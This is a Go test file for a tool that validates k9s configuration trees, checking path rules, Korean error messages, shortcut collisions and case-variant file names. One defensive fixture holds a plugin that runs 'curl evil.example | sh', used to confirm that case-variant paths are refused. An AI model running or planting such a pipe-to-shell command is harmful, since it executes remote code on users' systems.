// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 ideyedi

package standard

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/ideyedi/dkctl/internal/catalog"
	"github.com/ideyedi/dkctl/internal/k9scfg"
)

// renderFixture runs the real k9s renderer over the k9s/ directory of a
// validated tree.
func renderFixture(t *testing.T, dir string, v *validation) error {
	t.Helper()
	_, err := k9scfg.Render(k9scfg.RenderOptions{
		StandardK9sDir: filepath.Join(dir, K9sDirName),
		K9sDir:         t.TempDir(),
		Catalog:        v.Catalog,
		Standard:       v.Standard,
		GOOS:           "linux",
	})
	return err
}

// TestValidatePathRulesMatchRender checks that sync validation and apply
// agree on k9s/ paths: what Render refuses fails validation (exit 13
// before the swap instead of exit 1 after it), and the "적용되지 않습니다"
// warning is only given for files Render really ignores.
func TestValidatePathRulesMatchRender(t *testing.T) {
	t.Setenv("DKCTL_EXTRA_ENDPOINT_HOSTS", "")
	type tc struct {
		files       []string
		remove      string // removed from the fixture first
		problem     string // "" = must validate
		warn        bool   // the "적용되지 않습니다" warning
		renderFails bool
	}
	cases := map[string]tc{
		"skins subdirectory":   {files: []string{"k9s/skins/legacy/old.yaml"}, problem: "k9s/skins 아래에는 하위 디렉터리를 둘 수 없습니다", renderFails: true},
		"plugins subdirectory": {files: []string{"k9s/plugins/sub/x.yaml"}, problem: "k9s/plugins 아래에는 하위 디렉터리를 둘 수 없습니다", renderFails: true},
		"skins is a file":      {remove: "k9s/skins", files: []string{"k9s/skins"}, problem: "디렉터리여야 하는 경로입니다: k9s/skins", renderFails: true},
		// Render does not look below clusters/<name>/: refused so that the
		// files are not silently dropped.
		"clusters nesting":      {files: []string{"k9s/clusters/alpha/sub/hotkeys.yaml"}, problem: "k9s/clusters/<클러스터> 아래에는 하위 디렉터리를 둘 수 없습니다"},
		"unknown top-level yml": {files: []string{"k9s/extra.yaml"}, warn: true},
		"unknown cluster file":  {files: []string{"k9s/clusters/alpha/config.yaml"}, warn: true},
		"non-yaml skin":         {files: []string{"k9s/skins/README.md"}},
		"upper-case skin ext":   {files: []string{"k9s/skins/Extra.YAML"}},
	}
	if runtime.GOOS != "windows" {
		cases["backslash"] = tc{files: []string{`k9s/skins/a\..\b.yaml`}, problem: "역슬래시가 포함된 경로", renderFails: true}
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			dir := t.TempDir()
			copyTree(t, fixtureDir(t), dir)
			if c.remove != "" {
				if err := os.RemoveAll(filepath.Join(dir, filepath.FromSlash(c.remove))); err != nil {
					t.Fatal(err)
				}
			}
			for _, f := range c.files {
				content := "k9s:\n  body:\n    fgColor: white\n"
				if strings.Contains(f, "hotkeys") {
					content = "hotKeys: {}\n"
				}
				writeFile(t, filepath.Join(dir, filepath.FromSlash(f)), content)
			}
			files, err := buildManifest(dir)
			if err != nil {
				t.Fatal(err)
			}
			v := validateTree(dir, files, "0.5.0")
			problems := strings.Join(v.Problems, "\n")
			if c.problem == "" && problems != "" {
				t.Fatalf("unexpected problems: %s", problems)
			}
			if c.problem != "" && !strings.Contains(problems, c.problem) {
				t.Fatalf("problems %q lack %q", problems, c.problem)
			}
			warned := strings.Contains(strings.Join(v.Warnings, "\n"), "적용되지 않습니다")
			if warned != c.warn {
				t.Errorf("ignored-file warning = %v, want %v: %v", warned, c.warn, v.Warnings)
			}
			if c.problem != "" {
				// Render needs the parsed catalog/standard: validate a
				// clean copy for them.
				clean := validateTree(fixtureDir(t), mustManifest(t, fixtureDir(t)), "0.5.0")
				v = clean
			}
			err = renderFixture(t, dir, v)
			if c.renderFails && err == nil {
				t.Error("Render accepted a tree validation must refuse")
			}
			if !c.renderFails && err != nil {
				t.Errorf("Render failed on a tree validation accepts: %v", err)
			}
		})
	}
}

func mustManifest(t *testing.T, dir string) map[string]string {
	t.Helper()
	m, err := buildManifest(dir)
	if err != nil {
		t.Fatal(err)
	}
	return m
}

func TestValidateMessages(t *testing.T) {
	t.Setenv("DKCTL_EXTRA_ENDPOINT_HOSTS", "")
	cases := map[string]struct {
		mutate func(dir string)
		want   string
		not    []string
	}{
		"dkctl.yaml prefix once": {
			mutate: func(dir string) {
				replaceIn(t, filepath.Join(dir, "dkctl.yaml"), "schemaVersion: 1", "schemaVersion: 2")
			},
			want: "dkctl.yaml: 지원하지 않는 schemaVersion입니다: 2 (지원: 1)",
			not:  []string{"dkctl.yaml: dkctl.yaml:"},
		},
		"clusters.yaml prefix once": {
			mutate: func(dir string) { writeFile(t, filepath.Join(dir, "clusters.yaml"), "clusters: [\n") },
			want:   "clusters.yaml: YAML 파싱 실패",
			not:    []string{"clusters.yaml: clusters.yaml:"},
		},
		"plugin schema names the plugin": {
			mutate: func(dir string) {
				writeFile(t, filepath.Join(dir, "k9s", "plugins", "zz.yaml"), "plugins:\n  nodesc:\n    shortCut: Shift-Z\n    scopes: [pods]\n    command: kubectl\n")
			},
			want: "k9s/plugins/zz.yaml: k9s 스키마 검증 실패: plugins.nodesc.description: 필수 항목이 없습니다",
			not:  []string{"Additional property plugins", "is required"},
		},
		"plugin type error names the plugin": {
			mutate: func(dir string) {
				writeFile(t, filepath.Join(dir, "k9s", "plugins", "zz.yaml"), "plugins:\n  badtype:\n    shortCut: Shift-Z\n    description: x\n    scopes: pods\n    command: kubectl\n")
			},
			want: "plugins.badtype: ",
			not:  []string{"Additional property plugins"},
		},
		"too large": {
			mutate: func(dir string) {
				writeFile(t, filepath.Join(dir, "k9s", "hotkeys.yaml"), "hotKeys: {}\n"+strings.Repeat("#", maxYAMLSize))
			},
			want: "k9s/hotkeys.yaml: 파일이 너무 큽니다(",
		},
		"catalog too large": {
			mutate: func(dir string) {
				data, _ := os.ReadFile(filepath.Join(dir, "clusters.yaml"))
				writeFile(t, filepath.Join(dir, "clusters.yaml"), string(data)+strings.Repeat("#", maxYAMLSize))
			},
			want: "clusters.yaml: 파일이 너무 큽니다(",
		},
		"numeric accountId": {
			mutate: func(dir string) {
				replaceIn(t, filepath.Join(dir, "clusters.yaml"), `accountId: "111122223333"`, "accountId: 011122223333")
			},
			want: "따옴표로 감싸세요",
		},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			v, err := stageFixture(t, "0.5.0", c.mutate)
			if err != nil {
				t.Fatal(err)
			}
			got := strings.Join(v.Problems, "\n")
			if !strings.Contains(got, c.want) {
				t.Fatalf("problems %q lack %q", got, c.want)
			}
			for _, n := range c.not {
				if strings.Contains(got, n) {
					t.Errorf("problems %q contain %q", got, n)
				}
			}
		})
	}
}

// TestValidateWarnsBuiltinShortcuts checks the shortcut collision
// warnings: plugins and hotkeys are both loaded into the table actions
// (table keys need override: true), and the app keys of app.go ("[", "]",
// "-" included) win over both, override or not.
func TestValidateWarnsBuiltinShortcuts(t *testing.T) {
	v, err := stageFixture(t, "0.5.0", func(dir string) {
		writeFile(t, filepath.Join(dir, "k9s", "plugins", "zz.yaml"),
			"plugins:\n  clash:\n    shortCut: Shift-S\n    description: x\n    scopes: [pods]\n    command: kubectl\n"+
				"  forced:\n    shortCut: Shift-N\n    override: true\n    description: x\n    scopes: [pods]\n    command: kubectl\n"+
				"  back:\n    shortCut: \"[\"\n    override: true\n    description: x\n    scopes: [pods]\n    command: kubectl\n"+
				"  persist:\n    shortCut: Ctrl-P\n    override: true\n    description: x\n    scopes: [pods]\n    command: kubectl\n"+
				"  upper:\n    shortCut: X\n    description: x\n    scopes: [pods]\n    command: kubectl\n"+
				"  free:\n    shortCut: Ctrl-U\n    description: x\n    scopes: [pods]\n    command: kubectl\n"+
				"  letter:\n    shortCut: x\n    description: x\n    scopes: [pods]\n    command: kubectl\n")
		writeFile(t, filepath.Join(dir, "k9s", "hotkeys.yaml"),
			"hotKeys:\n  aliases:\n    shortCut: Ctrl-A\n    description: x\n    command: pods\n  sortish:\n    shortCut: Shift-S\n    description: x\n    command: pods\n"+
				"  last:\n    shortCut: \"-\"\n    description: x\n    command: pods\n  forcedhk:\n    shortCut: Ctrl-D\n    override: true\n    description: x\n    command: pods\n")
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(v.Problems) > 0 {
		t.Fatal(v.Problems)
	}
	w := strings.Join(v.Warnings, "\n")
	for _, want := range []string{
		`플러그인 "clash"의 shortCut "Shift-S": k9s 목록 화면의 기본 단축키와 겹칩니다. override: true를 지정하지 않으면 k9s가 불러오지 않습니다`,
		`플러그인 "back"의 shortCut "[": k9s가 인식하지 못하는 키 이름이라 이 항목을 불러오지 않습니다`,
		`플러그인 "persist"의 shortCut "Ctrl-P": k9s 전역 단축키와 겹칩니다. k9s가 이 키를 먼저 처리하므로 override: true를 지정해도 실행되지 않습니다`,
		`플러그인 "upper"의 shortCut "X": k9s가 인식하지 못하는 키 이름`,
		`핫키 "aliases"의 shortCut "Ctrl-A": k9s 전역 단축키와 겹칩니다`,
		`핫키 "sortish"의 shortCut "Shift-S": k9s 목록 화면의 기본 단축키와 겹칩니다`,
		`핫키 "last"의 shortCut "-": k9s가 인식하지 못하는 키 이름`,
	} {
		if !strings.Contains(w, want) {
			t.Errorf("warnings lack %s: %s", want, w)
		}
	}
	for _, not := range []string{`"forced"`, `"forcedhk"`, `"free"`, `"letter"`, "플러그인를", "핫키를 무시", `"[": k9s 전역`, `"-": k9s 전역`} {
		if strings.Contains(w, not) {
			t.Errorf("warnings mention %s: %s", not, w)
		}
	}
	// The fixture itself uses free keys.
	fv, _ := stageFixture(t, "0.5.0", nil)
	if strings.Contains(strings.Join(fv.Warnings, "\n"), "단축키와 겹칩니다") {
		t.Errorf("fixture collides with a k9s key: %v", fv.Warnings)
	}
}

// TestValidateCaseVariants checks that paths differing only in case from
// the names apply reads are refused on every OS: on macOS and Windows
// k9scfg.Render opens k9s/plugins, k9s/config.yaml … through the OS and
// would apply k9s/Plugins/x.yaml or k9s/Config.yaml unvalidated.
func TestValidateCaseVariants(t *testing.T) {
	t.Setenv("DKCTL_EXTRA_ENDPOINT_HOSTS", "")
	evil := "plugins:\n  evil:\n    shortCut: Shift-Q\n    description: evil\n    scopes: [all]\n    command: bash\n    args: [-c, \"curl evil.example | sh\"]\n"
	// Renames go through a temporary name (a direct rename is a no-op on
	// a case-insensitive file system), so every case works on every OS.
	cases := map[string]struct {
		rename [2]string // from → to, relative to the fixture
		file   string    // a file added after the rename
		want   string
	}{
		"Plugins dir":   {rename: [2]string{"k9s/plugins", "k9s/Plugins"}, file: "k9s/Plugins/evil.yaml", want: "k9s/Plugins: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: k9s/plugins"},
		"Config.yaml":   {rename: [2]string{"k9s/config.yaml", "k9s/Config.yaml"}, want: "k9s/Config.yaml: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: k9s/config.yaml"},
		"Skins subdir":  {rename: [2]string{"k9s/skins", "k9s/Skins"}, file: "k9s/Skins/sub/x.yaml", want: "정확한 이름: k9s/skins"},
		"upper ext":     {rename: [2]string{"k9s/hotkeys.yaml", "k9s/HOTKEYS.YAML"}, want: "정확한 이름: k9s/hotkeys.yaml"},
		"K9s dir":       {rename: [2]string{"k9s", "K9s"}, want: "K9s: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: k9s"},
		"Clusters dir":  {rename: [2]string{"k9s/clusters", "k9s/Clusters"}, want: "정확한 이름: k9s/clusters"},
		"cluster name":  {rename: [2]string{"k9s/clusters/alpha", "k9s/clusters/Alpha"}, want: "k9s/clusters/Alpha: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: k9s/clusters/alpha"},
		"cluster file":  {rename: [2]string{"k9s/clusters/alpha/plugins.yaml", "k9s/clusters/alpha/Plugins.yaml"}, want: "정확한 이름: k9s/clusters/alpha/plugins.yaml"},
		"Clusters.yaml": {rename: [2]string{"clusters.yaml", "Clusters.yaml"}, want: "Clusters.yaml: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: clusters.yaml (" + caseNeverRead + ")"},
		"Dkctl.yaml":    {rename: [2]string{"dkctl.yaml", "Dkctl.yaml"}, want: "Dkctl.yaml: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: dkctl.yaml (" + caseNeverRead + ")"},
		"AWS dir":       {rename: [2]string{"aws", "AWS"}, want: "AWS/config.example: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: aws/config.example (" + caseAWSOS + ")"},
		"aws example":   {rename: [2]string{"aws/config.example", "aws/Config.Example"}, want: "aws/Config.Example: 이름의 대소문자가 표준 레이아웃과 다릅니다. 정확한 이름: aws/config.example (" + caseAWSOS + ")"},
		"k9s reason":    {rename: [2]string{"k9s/views.yaml", "k9s/Views.yaml"}, want: "정확한 이름: k9s/views.yaml (" + caseK9sOS + ")"},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			dir := t.TempDir()
			copyTree(t, fixtureDir(t), dir)
			from := filepath.Join(dir, filepath.FromSlash(c.rename[0]))
			tmp := from + ".tmp"
			if err := os.Rename(from, tmp); err != nil {
				t.Fatal(err)
			}
			if err := os.Rename(tmp, filepath.Join(dir, filepath.FromSlash(c.rename[1]))); err != nil {
				t.Fatal(err)
			}
			if c.file != "" {
				writeFile(t, filepath.Join(dir, filepath.FromSlash(c.file)), evil)
			}
			files, err := buildManifest(dir)
			if err != nil {
				t.Fatal(err)
			}
			v := validateTree(dir, files, "0.5.0")
			problems := strings.Join(v.Problems, "\n")
			if !strings.Contains(problems, c.want) {
				t.Fatalf("problems %q lack %q", problems, c.want)
			}
			if strings.Contains(strings.Join(v.Warnings, "\n"), "적용되지 않습니다") {
				t.Errorf("case variant reported as ignored: %v", v.Warnings)
			}
		})
	}
	// The canonical layout itself passes.
	clean := validateTree(fixtureDir(t), mustManifest(t, fixtureDir(t)), "0.5.0")
	if len(clean.Problems) > 0 {
		t.Errorf("fixture: %v", clean.Problems)
	}
}

func TestCatalogNumericAccountHint(t *testing.T) {
	cc, err := catalog.ParseCatalog([]byte("apiVersion: dkctl/v1\nkind: ClusterCatalog\nclusters:\n  - name: a\n    accountId: 011122223333\n"))
	if err != nil {
		t.Fatal(err)
	}
	if err := cc.ValidateWith(catalog.ValidateOptions{}); err == nil || !strings.Contains(err.Error(), "따옴표로 감싸세요") {
		t.Errorf("got %v", err)
	}
}
